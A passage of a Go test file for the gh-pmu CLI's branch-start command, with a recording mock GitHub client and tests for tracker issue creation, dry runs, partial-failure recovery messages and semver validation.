package cmd

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/rubrical-works/gh-pmu/internal/api"
	"github.com/rubrical-works/gh-pmu/internal/config"
	"github.com/spf13/cobra"
)

// setupBranchTestDir creates a temp directory with a .gh-pmu.json config file
// and changes to that directory. Returns cleanup function to restore original dir.
func setupBranchTestDir(t *testing.T, cfg *config.Config) func() {
	t.Helper()

	// Save original directory
	originalDir, err := os.Getwd()
	if err != nil {
		t.Fatalf("Failed to get current directory: %v", err)
	}

	// Create temp directory
	tempDir := t.TempDir()

	// Save config to temp directory
	configPath := filepath.Join(tempDir, ".gh-pmu.json")
	if err := cfg.Save(filepath.Dir(configPath)); err != nil {
		t.Fatalf("Failed to save test config: %v", err)
	}

	// Change to temp directory
	if err := os.Chdir(tempDir); err != nil {
		t.Fatalf("Failed to chdir to temp dir: %v", err)
	}

	// Return cleanup function
	return func() {
		_ = os.Chdir(originalDir)
	}
}

// mockBranchClient implements branchClient for testing
type mockBranchClient struct {
	// Return values
	createdIssue           *api.Issue
	openIssues             []api.Issue
	openIssuesByLabels     []api.Issue // For GetOpenIssuesByLabels
	closedIssues           []api.Issue
	project                *api.Project
	addedItemID            string
	issueByNumber          *api.Issue
	projectItemID          string
	projectItemIDs         map[string]string // issueID -> itemID mapping for per-issue returns
	projectItemFieldValue  string
	projectItemFieldValues map[string]string // itemID -> fieldValue mapping for per-issue status
	// field name -> itemID -> value; when set, it alone answers reads of
	// "Branch", "Release" and any field it names.
	branchFieldValues    map[string]map[string]string
	projectFields        []api.ProjectField // nil is a board with Status and Branch
	projectItems         []api.ProjectItem
	minimalProjectItems  []api.MinimalProjectItem // For GetProjectItemsMinimal
	projectItemsByIssues []api.ProjectItem        // For GetProjectItemsByIssues
	subIssues            []api.SubIssue           // For GetSubIssues

	// Captured calls for verification
	createIssueCalls             []createIssueCall
	addToProjectCalls            []addToProjectCall
	setFieldCalls                []setFieldCall
	updateIssueBodyCalls         []updateIssueBodyCall
	writeFileCalls               []writeFileCall
	closeIssueCalls              []closeIssueCall
	gitTagCalls                  []gitTagCall
	getProjectItemsCalls         []getProjectItemsCall
	getProjectItemsMinimalCalls  []getProjectItemsCall
	getProjectItemsByIssuesCalls []getProjectItemsByIssuesCall
	getOpenIssuesByLabelsCalls   []getOpenIssuesByLabelsCall
	getSubIssuesCalls            []getSubIssuesCall
	addLabelCalls                []branchLabelCall
	removeLabelCalls             []branchLabelCall
	addSubIssueCalls             []subIssueLinkCall
	removeSubIssueCalls          []subIssueLinkCall
	gitCheckoutCalls             []string

	// Error injection
	createIssueErr             error
	getOpenIssuesErr           error
	getOpenIssuesByLabelsErr   error
	getClosedIssuesErr         error
	addToProjectErr            error
	setFieldErr                error
	setFieldErrs               map[string]error // fieldID -> error, ahead of setFieldErr
	getProjectErr              error
	getIssueErr                error
	getProjectItemErr          error
	getProjectItemFieldErr     error
	getFieldErrs               map[string]error // fieldID -> error, ahead of getProjectItemFieldErr
	getProjectFieldsErr        error
	reopenIssueErr             error
	getProjectItemsErr         error
	getProjectItemsMinimalErr  error
	getProjectItemsByIssuesErr error
	getSubIssuesErr            error
	addLabelErr                error
	removeLabelErr             error
	addSubIssueErr             error
	removeSubIssueErr          error
}

type subIssueLinkCall struct {
	parentIssueID string
	childIssueID  string
}

type branchLabelCall struct {
	owner     string
	repo      string
	issueID   string
	labelName string
}

// Helper types for call tracking
type createIssueCall struct {
	owner  string
	repo   string
	title  string
	body   string
	labels []string
}

type addToProjectCall struct {
	projectID string
	issueID   string
}

type setFieldCall struct {
	projectID string
	itemID    string
	fieldID   string
	value     string
}

type closeIssueCall struct {
	issueID string
}

type updateIssueBodyCall struct {
	issueID string
	body    string
}

type writeFileCall struct {
	path    string
	content string
}

type gitTagCall struct {
	tag     string
	message string
}

type getProjectItemsCall struct {
	projectID string
	filter    *api.ProjectItemsFilter
}

type getProjectItemsByIssuesCall struct {
	projectID string
	refs      []api.IssueRef
}

type getOpenIssuesByLabelsCall struct {
	owner  string
	repo   string
	labels []string
}

type getSubIssuesCall struct {
	owner  string
	repo   string
	number int
}

func (m *mockBranchClient) CreateIssue(owner, repo, title, body string, labels []string) (*api.Issue, error) {
	m.createIssueCalls = append(m.createIssueCalls, createIssueCall{
		owner:  owner,
		repo:   repo,
		title:  title,
		body:   body,
		labels: labels,
	})
	if m.createIssueErr != nil {
		return nil, m.createIssueErr
	}
	return m.createdIssue, nil
}

func (m *mockBranchClient) GetOpenIssuesByLabel(owner, repo, label string) ([]api.Issue, error) {
	if m.getOpenIssuesErr != nil {
		return nil, m.getOpenIssuesErr
	}
	return m.openIssues, nil
}

func (m *mockBranchClient) GetOpenIssuesByLabels(owner, repo string, labels []string) ([]api.Issue, error) {
	m.getOpenIssuesByLabelsCalls = append(m.getOpenIssuesByLabelsCalls, getOpenIssuesByLabelsCall{
		owner:  owner,
		repo:   repo,
		labels: labels,
	})
	if m.getOpenIssuesByLabelsErr != nil {
		return nil, m.getOpenIssuesByLabelsErr
	}
	return m.openIssuesByLabels, nil
}

func (m *mockBranchClient) GetSubIssues(owner, repo string, number int) ([]api.SubIssue, error) {
	m.getSubIssuesCalls = append(m.getSubIssuesCalls, getSubIssuesCall{
		owner:  owner,
		repo:   repo,
		number: number,
	})
	if m.getSubIssuesErr != nil {
		return nil, m.getSubIssuesErr
	}
	return m.subIssues, nil
}

func (m *mockBranchClient) GetClosedIssuesByLabel(owner, repo, label string) ([]api.Issue, error) {
	if m.getClosedIssuesErr != nil {
		return nil, m.getClosedIssuesErr
	}
	return m.closedIssues, nil
}

func (m *mockBranchClient) AddIssueToProject(projectID, issueID string) (string, error) {
	m.addToProjectCalls = append(m.addToProjectCalls, addToProjectCall{
		projectID: projectID,
		issueID:   issueID,
	})
	if m.addToProjectErr != nil {
		return "", m.addToProjectErr
	}
	return m.addedItemID, nil
}

func (m *mockBranchClient) SetProjectItemField(projectID, itemID, fieldID, value string) error {
	m.setFieldCalls = append(m.setFieldCalls, setFieldCall{
		projectID: projectID,
		itemID:    itemID,
		fieldID:   fieldID,
		value:     value,
	})
	if err, ok := m.setFieldErrs[fieldID]; ok {
		return err
	}
	return m.setFieldErr
}

func (m *mockBranchClient) GetProject(owner string, number int) (*api.Project, error) {
	if m.getProjectErr != nil {
		return nil, m.getProjectErr
	}
	return m.project, nil
}

func (m *mockBranchClient) GetIssueByNumber(owner, repo string, number int) (*api.Issue, error) {
	if m.getIssueErr != nil {
		return nil, m.getIssueErr
	}
	return m.issueByNumber, nil
}

func (m *mockBranchClient) GetProjectItemID(projectID, issueID string) (string, error) {
	if m.getProjectItemErr != nil {
		return "", m.getProjectItemErr
	}
	// Check per-issue mapping first
	if m.projectItemIDs != nil {
		if itemID, ok := m.projectItemIDs[issueID]; ok {
			return itemID, nil
		}
		// If map is set but issueID not found, return error (not found)
		return "", fmt.Errorf("project item not found for issue %s", issueID)
	}
	return m.projectItemID, nil
}

func (m *mockBranchClient) GetProjectItemFieldValue(projectID, itemID, fieldID string) (string, bool, error) {
	if err, ok := m.getFieldErrs[fieldID]; ok {
		return "", false, err
	}
	if m.getProjectItemFieldErr != nil {
		return "", false, m.getProjectItemFieldErr
	}
	isBranch := fieldID == BranchFieldName || fieldID == LegacyReleaseFieldName
	if m.branchFieldValues != nil && (isBranch || m.branchFieldValues[fieldID] != nil) {
		value := m.branchFieldValues[fieldID][itemID]
		return value, value != "", nil
	}
	value, present := m.projectItemFieldValue, m.projectItemFieldValue != ""
	// Check per-item mapping first
	if perItem, ok := m.projectItemFieldValues[itemID]; ok {
		value, present = perItem, true
	}
	// The values above answer status and branch reads alike, and a status
	// option is never an issue's branch.
	if isBranch && slices.Contains([]string{"Parking Lot", "In Progress", "Ready", "Backlog"}, value) {
		return "", false, nil
	}
	return value, present, nil
}

func (m *mockBranchClient) GetProjectFields(projectID string) ([]api.ProjectField, error) {
	if m.getProjectFieldsErr != nil {
		return nil, m.getProjectFieldsErr
	}
	// close writes only the fields the board has (#1170).
	if m.projectFields == nil {
		return []api.ProjectField{{Name: "Status"}, {Name: "Branch"}}, nil
	}
	return m.projectFields, nil
}

func (m *mockBranchClient) GetProjectItems(projectID string, filter *api.ProjectItemsFilter) ([]api.ProjectItem, error) {
	m.getProjectItemsCalls = append(m.getProjectItemsCalls, getProjectItemsCall{
		projectID: projectID,
		filter:    filter,
	})
	if m.getProjectItemsErr != nil {
		return nil, m.getProjectItemsErr
	}
	return m.projectItems, nil
}

func (m *mockBranchClient) GetProjectItemsMinimal(projectID string, filter *api.ProjectItemsFilter) ([]api.MinimalProjectItem, error) {
	m.getProjectItemsMinimalCalls = append(m.getProjectItemsMinimalCalls, getProjectItemsCall{
		projectID: projectID,
		filter:    filter,
	})
	if m.getProjectItemsMinimalErr != nil {
		return nil, m.getProjectItemsMinimalErr
	}
	// If minimalProjectItems is set, return it
	if m.minimalProjectItems != nil {
		return m.minimalProjectItems, nil
	}
	// Otherwise, convert projectItems to minimal items for backward compatibility
	var minimal []api.MinimalProjectItem
	for _, item := range m.projectItems {
		if item.Issue != nil {
			repo := ""
			if item.Issue.Repository.Owner != "" && item.Issue.Repository.Name != "" {
				repo = item.Issue.Repository.Owner + "/" + item.Issue.Repository.Name
			}
			minimal = append(minimal, api.MinimalProjectItem{
				IssueID:     item.Issue.ID,
				IssueNumber: item.Issue.Number,
				IssueState:  item.Issue.State,
				Repository:  repo,
				FieldValues: item.FieldValues,
			})
		}
	}
	return minimal, nil
}

func (m *mockBranchClient) GetProjectItemsByIssues(projectID string, refs []api.IssueRef) ([]api.ProjectItem, error) {
	m.getProjectItemsByIssuesCalls = append(m.getProjectItemsByIssuesCalls, getProjectItemsByIssuesCall{
		projectID: projectID,
		refs:      refs,
	})
	if m.getProjectItemsByIssuesErr != nil {
		return nil, m.getProjectItemsByIssuesErr
	}
	// If projectItemsByIssues is set, return it
	if m.projectItemsByIssues != nil {
		return m.projectItemsByIssues, nil
	}
	// Otherwise, filter projectItems to match the requested refs
	var result []api.ProjectItem
	for _, item := range m.projectItems {
		if item.Issue == nil {
			continue
		}
		for _, ref := range refs {
			if item.Issue.Number == ref.Number &&
				item.Issue.Repository.Owner == ref.Owner &&
				item.Issue.Repository.Name == ref.Repo {
				result = append(result, item)
				break
			}
		}
	}
	return result, nil
}

func (m *mockBranchClient) UpdateIssueBody(issueID, body string) error {
	m.updateIssueBodyCalls = append(m.updateIssueBodyCalls, updateIssueBodyCall{
		issueID: issueID,
		body:    body,
	})
	return nil
}

func (m *mockBranchClient) WriteFile(path, content string) error {
	m.writeFileCalls = append(m.writeFileCalls, writeFileCall{
		path:    path,
		content: content,
	})
	return nil
}

func (m *mockBranchClient) MkdirAll(path string) error {
	return nil
}

func (m *mockBranchClient) CloseIssue(issueID string, stateReason string) error {
	m.closeIssueCalls = append(m.closeIssueCalls, closeIssueCall{
		issueID: issueID,
	})
	return nil
}

func (m *mockBranchClient) ReopenIssue(issueID string) error {
	if m.reopenIssueErr != nil {
		return m.reopenIssueErr
	}
	return nil
}

func (m *mockBranchClient) GitTag(tag, message string) error {
	m.gitTagCalls = append(m.gitTagCalls, gitTagCall{
		tag:     tag,
		message: message,
	})
	return nil
}

func (m *mockBranchClient) GitCheckoutNewBranch(branch string) error {
	m.gitCheckoutCalls = append(m.gitCheckoutCalls, branch)
	return nil
}

func (m *mockBranchClient) AddLabelToIssue(owner, repo, issueID, labelName string) error {
	m.addLabelCalls = append(m.addLabelCalls, branchLabelCall{
		owner:     owner,
		repo:      repo,
		issueID:   issueID,
		labelName: labelName,
	})
	return m.addLabelErr
}

func (m *mockBranchClient) RemoveLabelFromIssue(owner, repo, issueID, labelName string) error {
	m.removeLabelCalls = append(m.removeLabelCalls, branchLabelCall{
		owner:     owner,
		repo:      repo,
		issueID:   issueID,
		labelName: labelName,
	})
	return m.removeLabelErr
}

func (m *mockBranchClient) AddSubIssue(parentIssueID, childIssueID string) error {
	m.addSubIssueCalls = append(m.addSubIssueCalls, subIssueLinkCall{
		parentIssueID: parentIssueID,
		childIssueID:  childIssueID,
	})
	return m.addSubIssueErr
}

func (m *mockBranchClient) RemoveSubIssue(parentIssueID, childIssueID string) error {
	m.removeSubIssueCalls = append(m.removeSubIssueCalls, subIssueLinkCall{
		parentIssueID: parentIssueID,
		childIssueID:  childIssueID,
	})
	return m.removeSubIssueErr
}

// testBranchConfig returns a test configuration for release tests
func testBranchConfig() *config.Config {
	return &config.Config{
		Project: config.Project{
			Owner:  "testowner",
			Number: 1,
		},
		Repositories: []string{"testowner/testrepo"},
		Fields: map[string]config.Field{
			"status": {
				Field: "Status",
				Values: map[string]string{
					"in_progress": "In progress",
				},
			},
		},
	}
}

// setupMockForBranch creates a mock configured for release start tests
func setupMockForBranch() *mockBranchClient {
	return &mockBranchClient{
		openIssues: []api.Issue{}, // No active releases
		createdIssue: &api.Issue{
			ID:     "ISSUE_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			URL:    "https://github.com/testowner/testrepo/issues/100",
		},
		project: &api.Project{
			ID:     "PROJECT_1",
			Number: 1,
			Title:  "Test Project",
		},
		addedItemID: "ITEM_456",
	}
}

// Helper to create a test command with captured output
func newTestBranchCmd() (*cobra.Command, *bytes.Buffer) {
	cmd := &cobra.Command{Use: "release"}
	buf := new(bytes.Buffer)
	cmd.SetOut(buf)
	cmd.SetErr(buf)
	return cmd, buf
}

// =============================================================================
// REQ-017: Start Release
// =============================================================================

// AC-017-1: Given `release start --branch release/v1.2.0`, Then tracker issue created: "Branch: release/v1.2.0"
func TestRunBranchStartWithDeps_CreatesTrackerIssue(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchStartOptions{
		branchName: "release/v1.2.0",
	}

	expectedTitle := "Branch: release/v1.2.0"

	// ACT
	err := runBranchStartWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify CreateIssue was called
	if len(mock.createIssueCalls) != 1 {
		t.Fatalf("Expected 1 CreateIssue call, got %d", len(mock.createIssueCalls))
	}

	call := mock.createIssueCalls[0]

	// Verify title matches expected pattern
	if call.title != expectedTitle {
		t.Errorf("Expected title '%s', got '%s'", expectedTitle, call.title)
	}
}

// #929: --dry-run checks for an active branch and resolves the project, then
// prints the plan without creating the git branch, the tracker or any field.
func TestRunBranchStartWithDeps_DryRunWritesNothing(t *testing.T) {
	mock := setupMockForBranch()
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()
	opts := &branchStartOptions{branchName: "release/v1.2.0", dryRun: true}

	if err := runBranchStartWithDeps(cmd, opts, cfg, mock); err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if len(mock.gitCheckoutCalls) != 0 || len(mock.createIssueCalls) != 0 ||
		len(mock.addToProjectCalls) != 0 || len(mock.setFieldCalls) != 0 {
		t.Errorf("dry run wrote: checkout=%v create=%d add=%d fields=%d",
			mock.gitCheckoutCalls, len(mock.createIssueCalls), len(mock.addToProjectCalls), len(mock.setFieldCalls))
	}
	for _, want := range []string{"Dry run", "release/v1.2.0", "Branch: release/v1.2.0", "branch"} {
		if !strings.Contains(buf.String(), want) {
			t.Errorf("expected %q in dry-run output, got:\n%s", want, buf.String())
		}
	}
}

// #929: a dry run still refuses when a branch is already active — it checks
// what the real run checks.
func TestRunBranchStartWithDeps_DryRunStillRejectsActiveBranch(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{{Number: 5, Title: "Branch: release/v1.1.0"}}
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	err := runBranchStartWithDeps(cmd, &branchStartOptions{branchName: "release/v1.2.0", dryRun: true}, cfg, mock)
	if err == nil || !strings.Contains(err.Error(), "active branch exists") {
		t.Fatalf("expected 'active branch exists', got: %v", err)
	}
}

func TestBranchStartCommand_HasDryRunFlag(t *testing.T) {
	if newBranchStartCommand().Flags().Lookup("dry-run") == nil {
		t.Fatal("Expected branch start to define --dry-run")
	}
}

func TestRunBranchStartWithDeps_TrackerFailureIncludesRecoveryGuidance(t *testing.T) {
	// #871 finding 4: the git branch is created before the tracker/project setup.
	// A failure at any later step leaves partial state, so each one must report
	// the cause and give recovery guidance naming the branch.
	const branch = "release/v1.2.0"

	tests := []struct {
		name     string
		fail     func(*mockBranchClient, error)
		wantErr  string
		wantHint string
	}{
		{
			name:    "creating the tracker issue",
			fail:    func(m *mockBranchClient, err error) { m.createIssueErr = err },
			wantErr: "partial success: created git branch release/v1.2.0, but create the tracker issue failed: boom",
			wantHint: `Partial state: git branch "release/v1.2.0" was created and checked out but has no tracker. ` +
				"Fix the problem, then run 'git checkout -', then 'git branch -D release/v1.2.0', " +
				"then 'gh pmu branch start --name release/v1.2.0'.\n",
		},
		{
			name:    "getting the project",
			fail:    func(m *mockBranchClient, err error) { m.getProjectErr = err },
			wantErr: "partial success: created git branch release/v1.2.0 and tracker issue #100, but get the project failed: boom",
			wantHint: `Partial state: git branch "release/v1.2.0" and tracker issue #100 exist but project setup did not complete. ` +
				"Fix the problem, then run 'gh pmu branch close release/v1.2.0 --yes', then 'git checkout -', " +
				"then 'git branch -D release/v1.2.0', then 'gh pmu branch start --name release/v1.2.0'.\n",
		},
		{
			name:    "adding the issue to the project",
			fail:    func(m *mockBranchClient, err error) { m.addToProjectErr = err },
			wantErr: "partial success: created git branch release/v1.2.0 and tracker issue #100, but add the tracker to the project failed: boom",
			wantHint: `Partial state: git branch "release/v1.2.0" and tracker issue #100 exist but the tracker is not on the project board. ` +
				"Fix the problem, then run 'gh pmu branch close release/v1.2.0 --yes', then 'git checkout -', " +
				"then 'git branch -D release/v1.2.0', then 'gh pmu branch start --name release/v1.2.0'.\n",
		},
		{
			name:    "setting the status",
			fail:    func(m *mockBranchClient, err error) { m.setFieldErr = err },
			wantErr: "partial success: created git branch release/v1.2.0 and tracker issue #100 on the project, but set the status failed: boom",
			wantHint: `Partial state: git branch "release/v1.2.0" and tracker issue #100 exist and are on the board but the status was not set. ` +
				"Fix the problem, then run 'gh pmu move 100 --status in_progress'.\n",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			cause := errors.New("boom")
			mock := setupMockForBranch()
			tt.fail(mock, cause)
			cfg := testBranchConfig()
			cleanup := setupBranchTestDir(t, cfg)
			defer cleanup()

			cmd, stdout := newTestBranchCmd()
			stderr := new(bytes.Buffer)
			cmd.SetErr(stderr)

			err := runBranchStartWithDeps(cmd, &branchStartOptions{branchName: branch}, cfg, mock)

			if !errors.Is(err, cause) {
				t.Fatalf("expected the error to wrap the cause, got: %v", err)
			}
			if err.Error() != tt.wantErr {
				t.Errorf("error = %q, want %q", err.Error(), tt.wantErr)
			}
			if stderr.String() != tt.wantHint {
				t.Errorf("stderr = %q, want %q", stderr.String(), tt.wantHint)
			}
			if stdout.Len() != 0 {
				t.Errorf("expected nothing on stdout, got: %q", stdout.String())
			}
		})
	}
}

// advisedCommandPattern matches a command a partial-start message quotes.
var advisedCommandPattern = regexp.MustCompile(`'((?:git|gh pmu) [^']*)'`)

func advisedCommands(t *testing.T, hint string) []string {
	t.Helper()
	var commands []string
	for _, match := range advisedCommandPattern.FindAllStringSubmatch(hint, -1) {
		commands = append(commands, match[1])
	}
	if len(commands) == 0 {
		t.Fatalf("the message advises no command: %q", hint)
	}
	return commands
}

// realCheckoutClient creates git branches through the real client, in the
// current directory.
type realCheckoutClient struct{ *mockBranchClient }

func (realCheckoutClient) GitCheckoutNewBranch(branch string) error {
	return (&api.Client{}).GitCheckoutNewBranch(branch)
}

// #1152: the commands a partial start advises, run in order from the state it
// left, end with the branch started.
func TestRunBranchStartWithDeps_AdvisedStepsRestartFromPartialState(t *testing.T) {
	const branch = "release/v1.2.0"
	cause := errors.New("boom")

	tests := []struct {
		name string
		fail func(*mockBranchClient, error)
	}{
		{"creating the tracker issue", func(m *mockBranchClient, err error) { m.createIssueErr = err }},
		{"getting the project", func(m *mockBranchClient, err error) { m.getProjectErr = err }},
		{"adding the issue to the project", func(m *mockBranchClient, err error) { m.addToProjectErr = err }},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			mock := setupMockForBranch()
			tt.fail(mock, cause)
			client := realCheckoutClient{mock}
			cfg := testBranchConfig()
			cleanup := setupBranchTestDir(t, cfg)
			defer cleanup()
			dir, err := os.Getwd()
			if err != nil {
				t.Fatal(err)
			}
			runGit(t, dir, "init")
			runGit(t, dir, "commit", "--allow-empty", "-m", "init")

			cmd, _ := newTestBranchCmd()
			stderr := new(bytes.Buffer)
			cmd.SetErr(stderr)
			if err := runBranchStartWithDeps(cmd, &branchStartOptions{branchName: branch}, cfg, client); !errors.Is(err, cause) {
				t.Fatalf("expected a partial start, got: %v", err)
			}

			// The tracker is open unless creating it is what failed.
			if mock.createIssueErr == nil {
				mock.openIssues = []api.Issue{{ID: mock.createdIssue.ID, Number: 100, Title: "Branch: " + branch}}
			}
			// The problem is fixed, and the advice is followed.
			tt.fail(mock, nil)
			restarted := false
			for _, command := range advisedCommands(t, stderr.String()) {
				next, _ := newTestBranchCmd()
				if args, ok := strings.CutPrefix(command, "git "); ok {
					runGit(t, dir, strings.Fields(args)...)
				} else if command == "gh pmu branch close "+branch+" --yes" {
					if err := runBranchCloseWithDeps(next, &branchCloseOptions{branchName: branch, yes: true}, cfg, client); err != nil {
						t.Fatalf("%q failed: %v", command, err)
					}
					if len(mock.closeIssueCalls) != 1 {
						t.Fatalf("%q did not close the tracker", command)
					}
					mock.openIssues = nil
				} else if command == "gh pmu branch start --name "+branch {
					if err := runBranchStartWithDeps(next, &branchStartOptions{branchName: branch}, cfg, client); err != nil {
						t.Fatalf("%q failed: %v", command, err)
					}
					restarted = true
				} else {
					t.Fatalf("unexpected advised command %q", command)
				}
			}
			if !restarted {
				t.Errorf("the advice does not start the branch again: %q", stderr.String())
			}
		})
	}
}

// #1152: under IDPF a tracker the board put in Backlog needs its branch to
// move to In progress, so the advised move names it.
func TestRunBranchStartWithDeps_AdvisedMoveSetsStatusFromBacklog(t *testing.T) {
	const branch = "release/v1.2.0"
	mock := setupMockForBranch()
	mock.setFieldErr = errors.New("boom")
	cfg := testBranchConfig()
	cfg.Framework = "IDPF"
	cfg.Fields["status"].Values["backlog"] = "Backlog"

	cmd, _ := newTestBranchCmd()
	stderr := new(bytes.Buffer)
	cmd.SetErr(stderr)
	if err := runBranchStartWithDeps(cmd, &branchStartOptions{branchName: branch}, cfg, mock); err == nil {
		t.Fatal("expected setting the status to fail")
	}

	commands := advisedCommands(t, stderr.String())
	args := strings.Fields(strings.TrimPrefix(commands[0], "gh pmu move "))
	move := newMoveCommand()
	if err := move.ParseFlags(args); err != nil {
		t.Fatalf("%q: %v", commands[0], err)
	}
	status, _ := move.Flags().GetString("status")
	branchFlag, _ := move.Flags().GetString("branch")

	tracker := &api.Issue{ID: "ISSUE_123", Number: 100, Title: "Branch: " + branch,
		Repository: api.Repository{Owner: "testowner", Name: "testrepo"}}
	board := newMockMoveClient()
	board.project = mock.project
	board.issues["testowner/testrepo#100"] = tracker
	board.projectItems = []api.ProjectItem{{ID: "ITEM_456", Issue: tracker,
		FieldValues: []api.FieldValue{{Field: "Status", Value: "Backlog"}}}}
	board.openIssuesByLabel["branch"] = []api.Issue{*tracker}

	var out bytes.Buffer
	move.SetOut(&out)
	opts := &moveOptions{status: status, branch: branchFlag}
	if err := runMoveWithDeps(move, move.Flags().Args(), opts, cfg, board); err != nil {
		t.Fatalf("%q failed: %v\n%s", commands[0], err, out.String())
	}
}

// #1152: without an in_progress alias, move cannot name the status start tried
// to set, so the message says to add one first.
func TestRunBranchStartWithDeps_StatusAdviceNamesMissingAlias(t *testing.T) {
	mock := setupMockForBranch()
	mock.setFieldErr = errors.New("boom")
	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{Field: "Status"}

	cmd, _ := newTestBranchCmd()
	stderr := new(bytes.Buffer)
	cmd.SetErr(stderr)
	if err := runBranchStartWithDeps(cmd, &branchStartOptions{branchName: "release/v1.2.0"}, cfg, mock); err == nil {
		t.Fatal("expected setting the status to fail")
	}

	const want = `add an "in_progress" value to fields.status.values in .gh-pmu.json`
	if !strings.Contains(stderr.String(), want) {
		t.Errorf("stderr = %q, want it to say to %s", stderr.String(), want)
	}
}

// AC-017-3: Given tracker issue created, Then has `branch` label
func TestRunBranchStartWithDeps_HasBranchLabel(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchStartOptions{
		branchName: "release/v1.2.0",
	}

	// ACT
	err := runBranchStartWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	if len(mock.createIssueCalls) != 1 {
		t.Fatalf("Expected 1 CreateIssue call, got %d", len(mock.createIssueCalls))
	}

	call := mock.createIssueCalls[0]
	hasLabel := false
	for _, label := range call.labels {
		if label == "branch" {
			hasLabel = true
			break
		}
	}
	if !hasLabel {
		t.Errorf("Expected 'branch' label, got labels: %v", call.labels)
	}
}

// AC-017-4: Given active branch exists, When running `release start`, Then error: "Active release exists"
func TestRunBranchStartWithDeps_ActiveReleaseExists_ReturnsError(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	// Simulate an existing active release
	mock.openIssues = []api.Issue{
		{
			ID:     "EXISTING_RELEASE",
			Number: 50,
			Title:  "Branch: release/v1.1.0",
			State:  "OPEN",
		},
	}
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchStartOptions{
		branchName: "release/v1.2.0",
	}

	// ACT
	err := runBranchStartWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatalf("Expected error for active branch exists, got nil")
	}

	errMsg := err.Error()
	if !strings.Contains(strings.ToLower(errMsg), "active branch") {
		t.Errorf("Expected error to mention 'active branch', got: %s", errMsg)
	}
}

// Test that release is added to project and status set to In Progress
func TestRunBranchStartWithDeps_AddsToProjectAndSetsStatus(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchStartOptions{
		branchName: "release/v1.2.0",
	}

	// ACT
	err := runBranchStartWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify issue was added to project
	if len(mock.addToProjectCalls) != 1 {
		t.Fatalf("Expected 1 AddIssueToProject call, got %d", len(mock.addToProjectCalls))
	}

	// Verify status field was set to In Progress
	statusSet := false
	for _, call := range mock.setFieldCalls {
		if call.value == "In progress" {
			statusSet = true
			break
		}
	}
	if !statusSet {
		t.Errorf("Expected status to be set to 'In progress', got calls: %+v", mock.setFieldCalls)
	}
}

// =============================================================================
// REQ-018: Version Validation
// =============================================================================

// AC-018-1: Given `release start --version 1.2.0`, Then accepted (valid semver)
func TestBranchValidateVersion_ValidSemver_Accepted(t *testing.T) {
	validVersions := []string{
		"1.2.0",
		"0.1.0",
		"10.20.30",
		"1.0.0",
	}

	for _, version := range validVersions {
		err := validateVersion(version)
		if err != nil {
			t.Errorf("Expected version '%s' to be valid, got error: %v", version, err)
		}
	}
}

// AC-018-2: Given `release start --version 1.2`, Then error: "invalid version format. Use semver: X.Y.Z"
func TestBranchValidateVersion_InvalidFormat_ReturnsError(t *testing.T) {
	invalidVersions := []string{
		"1.2",
		"1",
		"1.2.3.4",
		"abc",
		"1.2.x",
		"",
	}

	for _, version := range invalidVersions {
		err := validateVersion(version)
		if err == nil {
			t.Errorf("Expected version '%s' to be invalid, got no error", version)
			continue
		}

		const want = "invalid version format. Use semver: X.Y.Z"
		if err.Error() != want {
			t.Errorf("error = %q, want %q", err.Error(), want)
		}
	}
}

// AC-018-3: Given `release start --version v1.2.0`, Then accepted (v prefix allowed)
func TestBranchValidateVersion_VPrefixAllowed(t *testing.T) {
	versionsWithPrefix := []string{
		"v1.2.0",
		"v0.1.0",
		"v10.20.30",
	}

	for _, version := range versionsWithPrefix {
		err := validateVersion(version)
		if err != nil {
			t.Errorf("Expected version '%s' (with v prefix) to be valid, got error: %v", version, err)
		}
	}
}

// Test that branch names are used literally
func TestRunBranchStartWithDeps_BranchNameUsedLiterally(t *testing.T) {
	testCases := []struct {
		branch        string
		expectedTitle string
	}{
		{"release/v1.2.0", "Branch: release/v1.2.0"},
		{"patch/v1.1.1", "Branch: patch/v1.1.1"},
		{"hotfix-auth-bypass", "Branch: hotfix-auth-bypass"},
	}

	for _, tc := range testCases {
		t.Run(tc.branch, func(t *testing.T) {
			mock := setupMockForBranch()
			cfg := testBranchConfig()
			cleanup := setupBranchTestDir(t, cfg)
			defer cleanup()

			cmd, _ := newTestBranchCmd()
			opts := &branchStartOptions{
				branchName: tc.branch,
			}

			err := runBranchStartWithDeps(cmd, opts, cfg, mock)
			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}

			if len(mock.createIssueCalls) != 1 {
				t.Fatalf("Expected 1 CreateIssue call, got %d", len(mock.createIssueCalls))
			}

			if mock.createIssueCalls[0].title != tc.expectedTitle {
